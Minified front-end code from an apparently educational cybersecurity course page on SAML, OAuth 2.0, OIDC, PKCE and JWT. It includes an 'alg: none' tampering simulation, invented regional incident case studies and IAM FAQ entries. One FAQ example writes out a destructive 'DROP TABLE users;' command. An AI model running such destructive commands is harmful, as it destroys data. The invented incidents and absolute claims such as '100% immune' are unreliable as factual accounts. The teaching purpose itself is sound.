    jwt = sim.create_oidc_id_token("usr_10482", "susmita@bank.barrackpore.gov.in", nonce)
    print(f"Generated JWT ID Token:\\n{jwt[:40]}...{jwt[-30:]}")

    verification = sim.verify_oidc_id_token(jwt, expected_nonce=nonce)
    print(f"Token Verification: {verification['status']} for {verification.get('user')} (Role: {verification.get('role')})")

    # Test 3: SAML XML Signature Wrapping (XSW)
    print("\\n" + "=" * 80)
    print("[TEST 3]: SAML 2.0 XML SIGNATURE WRAPPING (XSW) FORENSICS")
    xsw_result = sim.simulate_saml_xsw_attack(has_xsw_injection=True)
    print(f"SAML Analysis : {xsw_result['verdict']}")
    print(f"Explanation   : {xsw_result['explanation']}")
    print("=" * 80)

if __name__ == "__main__":
    main()
`,R=()=>{t.useId(),t.useId();const[i,f]=t.useState(1),c=[{step:1,title:"1. Client Generates PKCE Parameters",actor:"Client SPA / Mobile App",action:"Generates high-entropy code_verifier ('d8f9a2b4...') and computes SHA-256 code_challenge ('7xK9mP...').",paramDesc:"code_challenge = BASE64URL(SHA-256(code_verifier)) with method S256."},{step:2,title:"2. Authorization Request with Code Challenge",actor:"Browser ➔ IdP /authorize",action:"Redirects user to Identity Provider with client_id, response_type=code, scope=openid, and code_challenge.",paramDesc:"The raw code_verifier stays secret in client memory!"},{step:3,title:"3. IdP Returns Ephemeral Authorization Code",actor:"IdP ➔ Browser Redirect",action:"User authenticates; IdP issues short-lived authorization_code ('auth_code_99182') bound to the stored challenge.",paramDesc:"Even if an attacker intercepts this code, they cannot redeem it without the secret verifier."},{step:4,title:"4. Token Redemption & Cryptographic Proof",actor:"Client ➔ IdP /token",action:"Client sends authorization_code + code_verifier. IdP hashes the verifier and verifies match before issuing ID Token & Access Token.",paramDesc:"100% immune to authorization code injection and interception!"}],m=c[i-1]||c[0],[a,v]=t.useState(!1),[r,b]=t.useState("RS256"),p=t.useMemo(()=>{let n=a?"GLOBAL_SUPER_ADMIN":"TREASURY_OFFICER",g="",d="",h="";return r==="none"?(g="CRITICAL VULNERABILITY: UNPROTECTED 'alg: none' TOKEN 🚨",d="bg-rose-950 text-rose-300 border-rose-700",h="Attacker stripped the signature and set alg to 'none'. Strict servers must reject unsigned tokens unconditionally."):a?(g="SIGNATURE VERIFICATION FAILED 🚨 (Tampering Detected)",d="bg-rose-950 text-rose-300 border-rose-700",h="Payload claims were modified from 'TREASURY_OFFICER' to 'GLOBAL_SUPER_ADMIN'. The cryptographic signature mismatch causes immediate rejection."):(g="JWT INTEGRITY & CLAIMS VERIFIED ✔",d="bg-emerald-950 text-emerald-300 border-emerald-700",h="Cryptographic signature matches header and payload bytes perfectly. Claims are authentic."),{role:n,status:g,badgeColor:d,reason:h}},[a,r]),[y,A]=t.useState("barrackpore_saml_xsw"),u={barrackpore_saml_xsw:{id:"barrackpore_saml_xsw",title:"Barrackpore Municipal Treasury: SAML XML Signature Wrapping (XSW)",location:"Municipal vendor portal managing vendor invoices of ₹1,20,00,000",engineers:"Susmita (SecOps Lead) & Debangshu (Senior Forensic Analyst)",threatScenario:"Penetration testing identified an XML Signature Wrapping (XSW) flaw where an attacker could duplicate the signed Assertion and inject a rogue admin Assertion to approve unauthorized invoices.",solution:"Replaced vulnerable XML DOM parser with strict XML Schema validator enforcing reference ID anchoring, and migrated modern vendor apps to OIDC PKCE.",outcome:"100% mitigation of XML signature manipulation; zero unauthorized invoice approvals."},kolkata_fintech_pkce:{id:"kolkata_fintech_pkce",title:"Salt Lake Sector V FinTech: OAuth 2.0 PKCE Hardening",location:"Mobile payment microservices processing 250,000 daily consumer transactions",engineers:"Mahima (Lead Cryptographer) & Mamata (Infrastructure Lead)",threatScenario:"Malicious mobile apps on Android devices registered custom URI schemes to intercept OAuth authorization codes.",solution:"Mandated RFC 7636 PKCE S256 method across all mobile clients and deprecated the legacy Implicit Grant (`response_type=token`).",outcome:"Interception of authorization codes became completely useless to adversaries; achieved PCI-DSS 4.0 requirement 8 compliance."},ichapur_defense_caep:{id:"ichapur_defense_caep",title:"Ichapur Ordnance Manufacturing: CAEP Real-Time Session Revocation",location:"Critical defense engineering terminals and manufacturing controllers",engineers:"Abhronila (CISO) & Incident Response Team",threatScenario:"When an engineer's device was flagged as infected with malware, active OAuth access tokens remained valid until natural expiration (60 minutes).",solution:"Deployed Continuous Access Evaluation Protocol (CAEP / Shared Signals), broadcasting instant session revocation events to all microservices within 200ms of threat detection.",outcome:"Eliminated the token expiration vulnerability window; immediate lockdown of compromised sessions across all defense microservices."}},l=u[y];return e.jsx("div",{className:"min-h-screen bg-slate-950 text-slate-100 p-4 md:p-8 space-y-8 font-sans",children:e.jsxs("div",{className:"max-w-6xl mx-auto space-y-8",children:[e.jsxs("header",{className:"bg-slate-900/80 border border-slate-800 rounded-2xl p-6 md:p-8 backdrop-blur-xl shadow-2xl space-y-4",children:[e.jsxs("div",{className:"flex flex-wrap items-center justify-between gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{className:"space-y-1",children:[e.jsxs("div",{className:"flex items-center gap-2",children:[e.jsx("span",{className:"px-3 py-1 bg-amber-950 text-amber-400 border border-amber-800 rounded-full text-xs font-semibold uppercase tracking-wider",children:"Module 005_005 • Topic 10"}),e.jsx("span",{className:"px-3 py-1 bg-slate-800 text-slate-300 rounded-full text-xs font-semibold",children:"BCA BCAC703 • Cyber Security"})]}),e.jsx("h1",{className:"text-2xl md:text-xl sm:text-2xl md:text-3xl font-bold text-white tracking-tight",children:"Single Sign-On (SSO) & Identity Protocols: SAML, OAuth 2.0 & OpenID Connect"})]}),e.jsxs("div",{className:"flex items-center gap-2",children:[e.jsx("span",{className:"text-xs text-slate-400",children:"Classroom Lab:"}),e.jsx("span",{className:"text-xs font-bold text-amber-400 bg-slate-950 px-3 py-1.5 rounded-lg border border-slate-800",children:"Barrackpore • West Bengal"})]})]}),e.jsxs("p",{className:"text-sm md:text-base text-slate-300 leading-relaxed",children:["Federated identity protocols form the backbone of modern enterprise Single Sign-On and cloud security. Dissect the architectural distinctions between ",e.jsx("strong",{children:"SAML 2.0"}),", ",e.jsx("strong",{children:"OAuth 2.0 (Authorization)"}),", and",e.jsx("strong",{children:"OpenID Connect 1.0 (Identity/Authentication)"}),". Master the ",e.jsx("strong",{children:"Authorization Code Flow with PKCE (RFC 7636)"}),", inspect ",e.jsx("strong",{children:"JSON Web Token (JWT) claims"}),", and analyze vulnerabilities including ",e.jsx("strong",{children:"XML Signature Wrapping (XSW)"}),"and ",e.jsx("strong",{children:"JWT algorithm confusion"}),"."]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"🔄"})," Studio 1: OAuth 2.0 / OIDC Authorization Code Flow with PKCE (RFC 7636)"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Step through how Proof Key for Code Exchange (PKCE) prevents authorization code interception on mobile and single-page apps."})]}),e.jsx("div",{className:"flex gap-2",children:[1,2,3,4].map(n=>e.jsxs("button",{onClick:()=>f(n),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all duration-200",i===n?"bg-amber-600 text-white shadow-lg shadow-amber-950":"bg-slate-950 text-slate-400 hover:text-white border border-slate-800"),children:["Step ",n]},n))})]}),e.jsxs("div",{className:"bg-slate-950 p-6 rounded-xl border border-slate-800 space-y-4",children:[e.jsxs("div",{className:"flex items-center justify-between border-b border-slate-800 pb-3",children:[e.jsx("span",{className:"text-sm font-bold text-white",children:m.title}),e.jsxs("span",{className:"text-xs font-mono text-amber-400 bg-amber-950 px-3 py-1 rounded-full border border-amber-800",children:["Actor: ",m.actor]})]}),e.jsxs("div",{className:"p-4 bg-slate-900 rounded-lg border border-slate-800 space-y-2 text-xs",children:[e.jsx("div",{className:"text-slate-200 font-semibold leading-relaxed",children:m.action}),e.jsx("div",{className:"text-[11px] text-cyan-300 font-mono",children:m.paramDesc})]}),e.jsx("div",{className:"pt-2",children:e.jsxs("svg",{className:"w-full h-32 bg-slate-900/60 rounded-xl p-2",viewBox:"0 0 700 100","aria-label":"PKCE Flow Diagram",children:[e.jsx("rect",{x:"30",y:"20",width:"160",height:"60",rx:"8",fill:"#1e1b4b",stroke:"#6366f1",strokeWidth:"1.5"}),e.jsx("text",{x:"110",y:"45",fill:"#c7d2fe",fontSize:"10",fontWeight:"bold",textAnchor:"middle",children:"Client App (SPA / Mobile)"}),e.jsx("text",{x:"110",y:"62",fill:"#94a3b8",fontSize:"8",textAnchor:"middle",children:"Holds secret code_verifier"}),e.jsx("path",{d:"M 195 50 L 295 50",stroke:i>=2?"#f59e0b":"#475569",strokeWidth:"2"}),e.jsx("polygon",{points:"295,47 305,50 295,53",fill:i>=2?"#f59e0b":"#475569"}),e.jsx("rect",{x:"310",y:"20",width:"170",height:"60",rx:"8",fill:"#064e3b",stroke:"#10b981",strokeWidth:"1.5"}),e.jsx("text",{x:"395",y:"45",fill:"#a7f3d0",fontSize:"10",fontWeight:"bold",textAnchor:"middle",children:"IdP Auth Server"}),e.jsx("text",{x:"395",y:"62",fill:"#94a3b8",fontSize:"8",textAnchor:"middle",children:"Stores code_challenge"}),e.jsx("path",{d:"M 485 50 L 585 50",stroke:i>=4?"#10b981":"#475569",strokeWidth:"2"}),e.jsx("polygon",{points:"585,47 595,50 585,53",fill:i>=4?"#10b981":"#475569"}),e.jsx("rect",{x:"600",y:"20",width:"80",height:"60",rx:"8",fill:"#450a0a",stroke:"#dc2626",strokeWidth:"1.5"}),e.jsx("text",{x:"640",y:"45",fill:"#fca5a5",fontSize:"10",fontWeight:"bold",textAnchor:"middle",children:"API Server"}),e.jsx("text",{x:"640",y:"62",fill:"#94a3b8",fontSize:"8",textAnchor:"middle",children:"Accepts JWT"})]})})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"🛡️"})," Studio 2: JSON Web Token (JWT) Structure & Tampering Sandbox"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Inspect JWT Header, Payload, and Signature. Toggle payload claims tampering and algorithm switching to observe verification results."})]}),e.jsx("div",{className:s("px-3 py-1 rounded-full text-xs font-bold border",p.badgeColor),children:p.status})]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-2 gap-6",children:[e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-4 text-xs",children:[e.jsx("span",{className:"font-bold text-slate-400 uppercase tracking-wider block",children:"Adversary Simulation Toggles"}),e.jsxs("label",{className:"flex items-center justify-between p-3 bg-slate-900 rounded-lg border border-slate-800 cursor-pointer",children:[e.jsxs("div",{children:[e.jsx("div",{className:"font-semibold text-white",children:"Tamper Role Claim in Payload"}),e.jsx("div",{className:"text-[10px] text-slate-400",children:"Escalate role from 'TREASURY_OFFICER' to 'GLOBAL_SUPER_ADMIN'"})]}),e.jsx("input",{type:"checkbox",checked:a,onChange:n=>v(n.target.checked),className:"accent-rose-500 w-4 h-4"})]}),e.jsxs("div",{className:"p-3 bg-slate-900 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-semibold text-white block",children:"Signing Algorithm (alg Header):"}),e.jsxs("div",{className:"flex gap-2",children:[e.jsx("button",{onClick:()=>b("RS256"),className:s("px-3 py-1 rounded text-xs font-bold transition-all",r==="RS256"?"bg-emerald-600 text-white":"bg-slate-800 text-slate-400 hover:text-white"),children:"RS256 (RSA Signature ✔)"}),e.jsx("button",{onClick:()=>b("none"),className:s("px-3 py-1 rounded text-xs font-bold transition-all",r==="none"?"bg-rose-600 text-white":"bg-slate-800 text-slate-400 hover:text-white"),children:"alg: none (Exploit Attack 🚨)"})]})]})]}),e.jsxs("div",{className:"bg-slate-950 p-5 rounded-xl border border-slate-800 space-y-3 flex flex-col justify-between text-xs",children:[e.jsxs("div",{className:"space-y-2 font-mono",children:[e.jsxs("div",{className:"p-2 bg-slate-900 rounded border border-indigo-800/40 text-indigo-300",children:[e.jsx("span",{className:"text-slate-500 font-bold block text-[10px]",children:"1. Header (Red/Purple):"}),`{"alg": "${r}", "typ": "JWT"}`]}),e.jsxs("div",{className:"p-2 bg-slate-900 rounded border border-cyan-800/40 text-cyan-300",children:[e.jsx("span",{className:"text-slate-500 font-bold block text-[10px]",children:"2. Payload (Cyan):"}),`{"sub": "usr_10482", "role": "${p.role}", "iss": "barrackpore.gov.in"}`]}),e.jsxs("div",{className:"p-2 bg-slate-900 rounded border border-emerald-800/40 text-emerald-300",children:[e.jsx("span",{className:"text-slate-500 font-bold block text-[10px]",children:"3. Signature (Green):"}),r==="none"?"[STRIPPED / EMPTY]":"RSA_SHA256_DIGEST_SIGNATURE"]})]}),e.jsxs("div",{className:"text-xs text-slate-300 leading-relaxed bg-slate-900 p-3 rounded-lg border border-slate-800",children:[e.jsx("strong",{className:"text-white",children:"Validation Verdict: "}),p.reason]})]})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-6 shadow-xl",children:[e.jsxs("div",{className:"flex items-center justify-between flex-wrap gap-4 border-b border-slate-800 pb-4",children:[e.jsxs("div",{children:[e.jsxs("h2",{className:"text-lg md:text-xl font-bold text-white flex items-center gap-2",children:[e.jsx("span",{children:"🏛️"})," Studio 3: Regional SOC Incident Response Drills (West Bengal)"]}),e.jsx("p",{className:"text-xs text-slate-400",children:"Case studies of SAML XSW attacks, OAuth PKCE implementations, and real-time CAEP session revocations."})]}),e.jsx("div",{className:"flex flex-wrap gap-2",children:Object.keys(u).map(n=>e.jsx("button",{onClick:()=>A(n),className:s("px-3 py-1.5 rounded-lg text-xs font-bold transition-all duration-200",y===n?"bg-amber-600 text-white shadow-lg shadow-amber-950":"bg-slate-950 text-slate-400 hover:text-white border border-slate-800"),children:n==="barrackpore_saml_xsw"?"Barrackpore SAML XSW":n==="kolkata_fintech_pkce"?"Kolkata OAuth PKCE":"Ichapur CAEP Revocation"},n))})]}),e.jsxs("div",{className:"bg-slate-950 p-6 rounded-xl border border-slate-800 space-y-4",children:[e.jsxs("div",{className:"flex items-center justify-between border-b border-slate-800 pb-3",children:[e.jsx("span",{className:"text-base font-bold text-white",children:l.title}),e.jsx("span",{className:"text-xs text-amber-400 font-mono bg-amber-950 px-3 py-1 rounded-full border border-amber-800",children:l.location})]}),e.jsxs("div",{className:"text-xs text-slate-400",children:[e.jsx("strong",{className:"text-slate-300",children:"Lead SecOps Engineers: "})," ",l.engineers]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-3 gap-4 text-xs",children:[e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-rose-400 uppercase text-[10px] tracking-wider block",children:"Threat Vector"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:l.threatScenario})]}),e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-amber-400 uppercase text-[10px] tracking-wider block",children:"Protocol Architecture"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:l.solution})]}),e.jsxs("div",{className:"bg-slate-900 p-4 rounded-lg border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-emerald-400 uppercase text-[10px] tracking-wider block",children:"Operational Outcome"}),e.jsx("p",{className:"text-slate-300 leading-relaxed",children:l.outcome})]})]})]})]}),e.jsxs("section",{className:"grid grid-cols-1 md:grid-cols-2 gap-6",children:[e.jsxs("div",{className:"bg-rose-950/20 border border-rose-900/40 rounded-2xl p-6 space-y-4",children:[e.jsxs("h3",{className:"text-base font-bold text-rose-400 flex items-center gap-2",children:[e.jsx("span",{children:"⚠️"})," Common Pitfalls & Flaws"]}),e.jsxs("ul",{className:"space-y-3 text-xs text-slate-300",children:[e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Using Raw OAuth 2.0 for Authentication:"})," Access tokens grant API permissions; they do not assert authenticated user identity without OIDC."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Calling `jwt.decode()` without `jwt.verify()`:"})," Deserializing claims without validating signatures allows attackers to spoof arbitrary admin tokens."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-rose-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Storing Tokens in `localStorage`:"})," Accessible to malicious JavaScript via Cross-Site Scripting (XSS); use HttpOnly cookies."]})]})]})]}),e.jsxs("div",{className:"bg-emerald-950/20 border border-emerald-900/40 rounded-2xl p-6 space-y-4",children:[e.jsxs("h3",{className:"text-base font-bold text-emerald-400 flex items-center gap-2",children:[e.jsx("span",{children:"🛡️"})," Identity Protocol Best Practices"]}),e.jsxs("ul",{className:"space-y-3 text-xs text-slate-300",children:[e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Mandate PKCE (S256) for All Clients:"})," Eliminate Authorization Code interception across mobile, SPA, and confidential apps."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Hardcode Permitted JWT Algorithms:"})," Explicitly whitelist `['RS256', 'ES256']` and reject `alg: none` and `HS256` key confusion."]})]}),e.jsxs("li",{className:"flex items-start gap-2",children:[e.jsx("span",{className:"text-emerald-400 font-bold",children:"•"}),e.jsxs("span",{children:[e.jsx("strong",{children:"Deploy Continuous Access Evaluation (CAEP):"})," Broadcast real-time security events to revoke sessions immediately upon threat detection."]})]})]})]})]}),e.jsxs("section",{className:"bg-slate-900/90 border border-slate-800 rounded-2xl p-6 space-y-4 shadow-xl",children:[e.jsxs("div",{className:"flex items-center gap-2 text-amber-400 font-bold text-base border-b border-slate-800 pb-3",children:[e.jsx("span",{children:"💡"})," Instructor Hints & Retention Checklist"]}),e.jsxs("div",{className:"grid grid-cols-1 md:grid-cols-2 gap-4 text-xs text-slate-300",children:[e.jsxs("div",{className:"bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-amber-300",children:"Think About:"}),e.jsx("p",{className:"leading-relaxed",children:"Why was the OAuth 2.0 Implicit Grant deprecated in OAuth 2.1? Because returning access tokens in URL fragments exposed them in browser history and proxy server logs! Always use Authorization Code Flow with PKCE!"})]}),e.jsxs("div",{className:"bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2",children:[e.jsx("span",{className:"font-bold text-emerald-300",children:"Student Checklist:"}),e.jsxs("ul",{className:"space-y-1.5 list-disc list-inside text-slate-400",children:[e.jsx("li",{children:"SAML = XML-based Enterprise Web SSO."}),e.jsx("li",{children:"OAuth 2.0 = Delegated API Authorization (Scopes & Access Tokens)."}),e.jsx("li",{children:"OpenID Connect (OIDC) = Identity layer on top of OAuth issuing ID Tokens."}),e.jsx("li",{children:"PKCE (RFC 7636) binds code_verifier to code_challenge via SHA-256."}),e.jsx("li",{children:"JWTs consist of Base64URL(Header) . Base64URL(Payload) . Base64URL(Signature)."})]})]})]})]}),e.jsxs("section",{className:"space-y-4",children:[e.jsxs("div",{className:"flex items-center gap-3",children:[e.jsx("div",{className:"p-2 rounded-lg bg-amber-950 border border-amber-800 text-amber-400 text-lg",children:"🐍"}),e.jsxs("div",{children:[e.jsx("h2",{className:"text-xl font-bold text-white",children:"Hands-on SSO & Identity Protocols Lab Script"}),e.jsx("p",{className:"text-xs text-slate-400",children:"Standalone Python script simulating SAML XSW validation, PKCE parameter generation, and OIDC JWT signature verification"})]})]}),e.jsx(E,{fileModule:_,title:"sso_identity_protocols.py",highlightLines:[25,45,65,85,105]})]}),e.jsx("section",{className:"space-y-4",children:e.jsx(I,{title:"Single Sign-On (SSO) & Identity Protocols FAQs",questions:k})}),e.jsx(C,{note:"For your BCA BCAC703 examination: Clearly distinguish between SAML 2.0 (XML enterprise federation), OAuth 2.0 (API delegated authorization), and OpenID Connect 1.0 (JWT identity authentication layer). Draw the complete Authorization Code Flow with PKCE (RFC 7636) showing code_verifier and code_challenge hashing. Detail the 3-part structure of JSON Web Tokens (JWT) and explain how XML Signature Wrapping (XSW) and JWT algorithm confusion attacks are executed and defended."}),e.jsx("section",{className:"space-y-4",children:e.jsx(w,{content:P,title:"Topic 10: SSO & Identity Protocols Study Guide",stampEnabled:!0,showDownload:!0,downloadButtonText:"Download Topic 10 Note",downloadFileName:"topic10_sso_protocols_note.txt"})})]})})},W=Object.freeze(Object.defineProperty({__proto__:null,default:R},Symbol.toStringTag,{value:"Module"})),N=[{id:1,question:"What are the four core pillars of an enterprise Identity and Access Management (IAM) program?",shortAnswer:"1. Authentication (verifying identity via FIDO2/MFA); 2. Authorization (enforcing RBAC/ABAC permissions); 3. Identity Governance and Administration - IGA (JML lifecycle and access reviews); 4. Privileged Access Management - PAM (securing administrative credentials and JIT elevation).",explanation:"These four pillars work synergistically to establish a Zero Trust identity perimeter.",hint:"Authentication, Authorization, IGA (Governance), and PAM (Privileged Access).",level:"Basic",codeExample:`// IAM Architecture Pillars:
// [IAM Framework] ➔ { Authentication (MFA), Authorization (ABAC), IGA (JML Lifecycle), PAM (JIT Elevation) }`},{id:2,question:"What is the primary difference between Role-Based Access Control (RBAC) and Attribute-Based Access Control (ABAC - NIST SP 800-162)?",shortAnswer:"RBAC grants permissions based statically on assigned user roles (e.g., 'Accountant'). ABAC evaluates dynamic contextual attributes across Subject (role, department), Resource (classification, value in ₹), Action (approve, read), and Environment (IP subnet, time of day, device posture).",explanation:"ABAC solves the 'Role Explosion' problem of RBAC by allowing fine-grained contextual policy rules.",hint:"RBAC uses static job roles; ABAC evaluates dynamic context (subject, resource, action, environment).",level:"Basic",codeExample:`// ABAC Policy Rule:
// Permit if: Subject.dept == 'Finance' && Resource.amount <= 500000 && Env.location == 'Barrackpore_HQ' && Env.time == 'WorkingHours'`},{id:3,question:"What is Role Explosion in legacy RBAC and how does ABAC eliminate it?",shortAnswer:"Role Explosion occurs when an enterprise creates thousands of hyper-specific roles (e.g., 'Finance_Officer_NightShift_Kolkata_Under50K') to handle minor permission variations, creating an unmanageable governance nightmare. ABAC replaces thousands of static roles with a few dynamic attribute rules.",explanation:"In an enterprise of 10,000 users, ABAC reduces 5,000 custom roles down to 20 core roles with contextual policies.",hint:"Creating thousands of custom roles for minor variations; eliminated by dynamic attribute policies.",level:"Moderate",codeExample:`// Role Explosion vs ABAC:
// RBAC: 5,000 discrete roles (e.g., 'Manager_Branch_14_Kolkata_Junior')
// ABAC: 1 role ('Manager') + Attribute checks: [Branch == user.branch, Limit <= 100000]`},{id:4,question:"What is the Joiner-Mover-Leaver (JML) identity lifecycle and why is the 'Mover' phase the most vulnerable to Privilege Creep?",shortAnswer:"Joiner: Automated birthright provisioning. Mover: Re-aligning access when an employee transfers departments. Leaver: Immediate de-provisioning upon resignation. The 'Mover' phase causes Privilege Creep because IT often assigns new permissions for the new role without revoking permissions from the old role.",explanation:"Over years, long-tenured employees accumulate excessive cumulative permissions across multiple departments.",hint:"Mover phase often adds new permissions without revoking old ones, leading to privilege creep.",level:"Moderate",codeExample:`// Privilege Creep Scenario:
// Year 1: Susmita is Helpdesk (Has AD Reset rights)
// Year 3: Susmita moves to Finance (Gets ERP Approval rights, but AD rights never revoked!)
// Result: Toxic accumulation of excessive privileges ❌`},{id:5,question:"What is System for Cross-domain Identity Management (SCIM 2.0 - RFC 7644) and how does it automate JML provisioning?",shortAnswer:"SCIM 2.0 is a standardized REST/JSON protocol for synchronizing user identities between identity providers (Okta, Entra ID) and downstream SaaS applications (Salesforce, AWS, Google Workspace). When an employee is created or deleted in HR, SCIM automatically provisions/deprovisions them across all connected apps.",explanation:"SCIM eliminates manual account creation and ensures immediate de-provisioning within seconds.",hint:"Standardized REST API for automatically provisioning and de-provisioning users across SaaS apps.",level:"Moderate",codeExample:`// SCIM 2.0 User Creation Request:
// POST /Users HTTP/1.1
// Host: example.com/scim/v2
// { "schemas": ["urn:ietf:params:scim:schemas:core:2.0:User"], "userName": "susmita@bank.in", "active": true }`},{id:6,question:"What is Zero Standing Privileges (ZSP) in modern Privileged Access Management (PAM)?",shortAnswer:"ZSP mandates that no administrative accounts (e.g., Domain Admin, Root) exist with permanent active permissions. All administrative privileges are held at ZERO by default and granted only Just-In-Time (JIT) for a temporary duration upon explicit justification and approval.",explanation:"If an adversary compromises a developer's credentials, they find zero permanent admin rights to exploit.",hint:"Zero permanent admin rights; privileges granted temporarily only when needed for specific tasks.",level:"Basic",codeExample:`// Zero Standing Privileges (ZSP):
// Engineer baseline permissions : Standard User (0 Admin rights)
// When server needs maintenance : Requests 45-min JIT elevation ➔ Automatically revoked at minute 46 ✔`},{id:7,question:"What is Just-In-Time (JIT) Privilege Elevation in PAM solutions (e.g., CyberArk / HashiCorp Boundary)?",shortAnswer:"JIT temporarily elevates an engineer's access to an administrative role or provisions an ephemeral, short-lived credential (e.g., a 30-minute SSH certificate) tied to a specific change ticket. Once the task is completed or time expires, privileges are automatically revoked.",explanation:"JIT eliminates standing administrative attack surfaces.",hint:"Temporary elevation of administrative rights for a fixed time window tied to a change ticket.",level:"Moderate",codeExample:`// JIT Elevation Workflow:
// Ticket #4018 Approved → Issues 30-min Ephemeral SSH Certificate → Access automatically expires at 15:30 IST.`},{id:8,question:"What is Separation of Duties (SoD) / Toxic Combinations in identity governance?",shortAnswer:"SoD is a risk management principle that prevents single individuals from possessing conflicting permissions that could enable fraud or bypass controls. A Toxic Combination is the co-existence of two incompatible roles (e.g., 'Invoice Creator' and 'Invoice Approver').",explanation:"SoD enforces Maker-Checker workflows, requiring at least two distinct individuals to authorize sensitive transactions.",hint:"Preventing a single user from having conflicting permissions (e.g., creating and approving payments).",level:"Basic",codeExample:`// Toxic Combination Violation:
// IF User.hasRole('PAYMENT_CREATOR') AND User.hasRole('PAYMENT_APPROVER')
// ➔ ALERT: "Maker-Checker SoD Violation Blocked! 🚨"`},{id:9,question:"What is an Orphan Account and why is it a primary vector in corporate ransomware breaches?",shortAnswer:"An Orphan Account is an active user account belonging to a departed employee, former contractor, or decommissioned service that was never de-provisioned. Because nobody monitors these dormant accounts, attackers use compromised credentials on orphan accounts to establish persistent, undetected footholds.",explanation:"Automated IGA de-provisioning via SCIM 2.0 eliminates orphan accounts immediately upon HR termination.",hint:"Active accounts belonging to former employees or contractors that were never de-provisioned.",level:"Basic",codeExample:`// Orphan Account Threat:
// Contractor departs in 2024 → VPN account remains active → Attacker buys VPN credentials on dark web in 2026 → Undetected breach! 🚨`},{id:10,question:"What is Privileged Session Recording and Keystroke Logging in enterprise PAM?",shortAnswer:"PAM proxies intercept and record the full video and keystroke streams of administrative SSH, RDP, and database sessions. Every command executed by a root administrator is indexed for real-time threat monitoring and forensic audit compliance.",explanation:"Session recording ensures complete non-repudiation and deters rogue insider sabotage.",hint:"Video and keystroke recording of all administrative SSH and RDP sessions through PAM proxies.",level:"Moderate",codeExample:`// PAM Session Monitoring:
// Admin opens SSH to Core Database ➔ CyberArk records full terminal stream: "DROP TABLE users;" ➔ Triggers instant SOC alarm!`},{id:11,question:"What is Dual-Custody Approval (Maker-Checker / Four-Eyes Principle) in high-value banking operations?",shortAnswer:"Dual-Custody requires two separate authorized individuals to complete a critical transaction: one person initiates or creates the transaction (Maker), and a second independent supervisor reviews and approves it (Checker).",explanation:"This eliminates single points of human failure, extortion, and rogue insider embezzlement.",hint:"Requires two separate people (Maker and Checker) to authorize critical high-value transactions.",level:"Basic",codeExample:`// Dual Custody Workflow:
// Step 1: Susmita (Maker) drafts transfer of ₹25,00,000.
// Step 2: Debangshu (Checker) receives notification and approves with FIDO2 key.
// Step 3: Bank core executes disbursement.`},{id:12,question:"What is an Identity Access Review (User Access Certification) in ISO 27001 and SOC 2 audits?",shortAnswer:"A mandatory periodic governance process (conducted quarterly or bi-annually) where department managers inspect the complete list of permissions, roles, and group memberships held by their subordinates and formally certify whether each entitlement is still required or should be revoked.",explanation:"Access reviews systematically detect and prune accumulated privilege creep across the enterprise.",hint:"Periodic manager audit formally certifying and revoking unnecessary subordinate permissions.",level:"Moderate",codeExample:`// Access Certification Campaign:
// Manager receives list: [Susmita: ERP_Admin (Revoke?), Salesforce_Viewer (Approve?)] → Manager clicks REVOKE on ERP_Admin.`},{id:13,question:"What is Break-Glass (Emergency) Access in enterprise IAM?",shortAnswer:"A highly audited, emergency-only procedure that grants immediate root/super-admin access during catastrophic outages when standard SSO or PAM systems are offline. Break-glass accounts use physical safe storage for credentials and trigger immediate alarms to executive leadership when checked out.",explanation:"Break-glass accounts guarantee operational recovery while maintaining strict audit oversight.",hint:"Emergency root access stored in physical safes, used only during catastrophic system outages.",level:"Moderate",codeExample:`// Break-Glass Protocol:
// 1. Central SSO offline → Director breaks physical safe seal for 'emergency_root' credentials.
